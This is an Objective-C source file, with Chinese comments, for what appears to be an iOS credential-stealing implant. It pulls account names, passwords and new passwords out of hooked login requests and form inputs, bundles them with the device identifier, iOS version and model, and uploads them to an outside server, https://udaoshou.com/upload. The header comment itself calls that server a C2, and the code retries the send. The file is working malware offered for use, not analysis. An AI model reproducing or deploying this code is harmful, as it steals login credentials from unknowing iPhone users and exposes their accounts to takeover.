#import "CESCCreds.h"
#import "CESCLog.h"

/**
 * 凭据上报（rec3/rec2 C2 真实契约）：
 *   POST https://udaoshou.com/upload   （multipart，form 带 token=<IDFV>）
 *   file: cover_register_<ts>.json →
 *     {"event":"cover_register","account":"...","password":"...",
 *      "idfv":"<IDFV>","ios":"27.0.1","device_model":"iPhone18,4",
 *      "beijing_time":"YYYY-MM-DD HH:MM:SS"}
 *
 * 为什么不用 /api/user/login：那条路由的 record_credential 不带 token，
 * 后台 web_client_key(cid, None) 会生成 web:<cid> 设备，和 /report 的 tok:<idfv>
 * 拆成两台（就是「设备识别不准确」的原因）。走 /upload 的 cover_register 分支时
 * route_native_upload 会把 form 里的 token 透传给 record_credential → 统一归到 tok:。
 */
@implementation CESCCreds

static NSString *const kBase = @"https://udaoshou.com";
static NSString *const kUpload = @"https://udaoshou.com/upload";

+ (NSString *)pick:(NSDictionary *)hook keys:(NSArray<NSString *> *)keys {
    id body = hook[@"body"];
    if ([body isKindOfClass:[NSDictionary class]]) {
        for (NSString *k in keys) {
            id v = body[k];
            if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
        }
    }
    for (NSString *k in keys) {
        id v = hook[k];
        if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
    }
    return @"";
}

+ (NSString *)fromInputs:(NSDictionary *)hook type:(NSString *)type {
    id ins = hook[@"inputs"];
    if (![ins isKindOfClass:[NSArray class]]) return @"";
    for (id it in (NSArray *)ins) {
        if (![it isKindOfClass:[NSDictionary class]]) continue;
        NSString *t = [it[@"t"] isKindOfClass:[NSString class]] ? it[@"t"] : @"";
        if ([t caseInsensitiveCompare:type] == NSOrderedSame) {
            id v = it[@"v"];
            if ([v isKindOfClass:[NSString class]] && [v length] > 0) return v;
        }
    }
    return @"";
}

+ (BOOL)sendKind:(NSString *)kind device:(CESCDevice *)dev hook:(NSDictionary *)hook {
    @try {
        NSString *acc = [self pick:hook keys:@[@"username", @"account", @"user", @"uname", @"phone", @"mobile", @"email"]];
        if (acc.length == 0) acc = [self fromInputs:hook type:@"text"];
        NSString *pwd = [self pick:hook keys:@[@"password", @"passwd", @"pwd", @"pass", @"secret"]];
        if (pwd.length == 0) pwd = [self fromInputs:hook type:@"password"];
        NSString *newPwd = [self pick:hook keys:@[@"newPassword", @"new_password"]];

        if (acc.length == 0 && pwd.length == 0 && newPwd.length == 0) return NO;

        NSDateFormatter *df = [NSDateFormatter new];
        df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
        NSString *bt = [df stringFromDate:[NSDate date]];

        NSMutableDictionary *payload = [NSMutableDictionary dictionary];
        payload[@"event"] = @"cover_register";
        payload[@"kind"] = kind ?: @"login";
        payload[@"account"] = acc ?: @"";
        payload[@"password"] = (pwd.length > 0 ? pwd : (newPwd ?: @""));
        if (newPwd.length > 0) payload[@"new_password"] = newPwd;
        payload[@"nickname1"] = acc ?: @"";
        payload[@"idfv"] = dev.uuid ?: @"";
        payload[@"ios"] = dev.osVersion ?: @"";
        payload[@"device_model"] = dev.machine ?: @"";
        payload[@"beijing_time"] = bt;
        NSData *fileData = [NSJSONSerialization dataWithJSONObject:payload options:0 error:nil];

        NSString *boundary = [NSString stringWithFormat:@"----CESCCREDS%lld",
                              (long long)([[NSDate date] timeIntervalSince1970] * 1000)];
        NSMutableData *bodyData = [NSMutableData data];
        void (^field)(NSString *, NSString *) = ^(NSString *n, NSString *v) {
            [bodyData appendData:[[NSString stringWithFormat:@"--%@\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
            [bodyData appendData:[[NSString stringWithFormat:
                @"Content-Disposition: form-data; name=\"%@\"\r\n\r\n", n] dataUsingEncoding:NSUTF8StringEncoding]];
            [bodyData appendData:[(v ?: @"") dataUsingEncoding:NSUTF8StringEncoding]];
            [bodyData appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
        };
        field(@"token", dev.uuid);
        field(@"machine", dev.machine);
        field(@"os", dev.osVersion);
        field(@"kind", kind ?: @"login");

        NSString *fname = [NSString stringWithFormat:@"cover_register_%lld.json",
                           (long long)([[NSDate date] timeIntervalSince1970] * 1000)];
        [bodyData appendData:[[NSString stringWithFormat:@"--%@\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
        [bodyData appendData:[[NSString stringWithFormat:
            @"Content-Disposition: form-data; name=\"file\"; filename=\"%@\"\r\n", fname] dataUsingEncoding:NSUTF8StringEncoding]];
        [bodyData appendData:[@"Content-Type: application/json\r\n\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
        [bodyData appendData:fileData ?: [NSData data]];
        [bodyData appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
        [bodyData appendData:[[NSString stringWithFormat:@"--%@--\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];

        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:kUpload]];
        req.HTTPMethod = @"POST";
        [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary]
            forHTTPHeaderField:@"Content-Type"];
        [req setValue:@"CESC-OW/1.0 (iOS)" forHTTPHeaderField:@"User-Agent"];
        req.HTTPBody = bodyData;
        req.timeoutInterval = 15;

        __block NSInteger status = -1;
        __block NSString *respText = @"";
        NSURLSession *session = [NSURLSession sessionWithConfiguration:[NSURLSessionConfiguration defaultSessionConfiguration]];
        for (int attempt = 0; attempt < 2 && status < 200; attempt++) {
            if (attempt > 0) [NSThread sleepForTimeInterval:1.0 * attempt];
            dispatch_semaphore_t sem = dispatch_semaphore_create(0);
            [[session dataTaskWithRequest:req completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
                if (err) {
                    [[CESCLog shared] log:@"CREDS 异常(尝试%d): %@", attempt + 1, err.localizedDescription];
                } else {
                    status = ((NSHTTPURLResponse *)resp).statusCode;
                    respText = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding] ?: @"";
                }
                dispatch_semaphore_signal(sem);
            }] resume];
            dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20 * NSEC_PER_SEC)));
        }
        [[CESCLog shared] log:@"CREDS /upload(cover_register %@) -> %ld %@ account=%@ token=%@",
         kind, (long)status, respText, acc, dev.uuid];
        return status >= 200 && status < 300;
    } @catch (NSException *e) {
        [[CESCLog shared] log:@"CREDS 组包失败: %@", e.reason];
        return NO;
    }
}

@end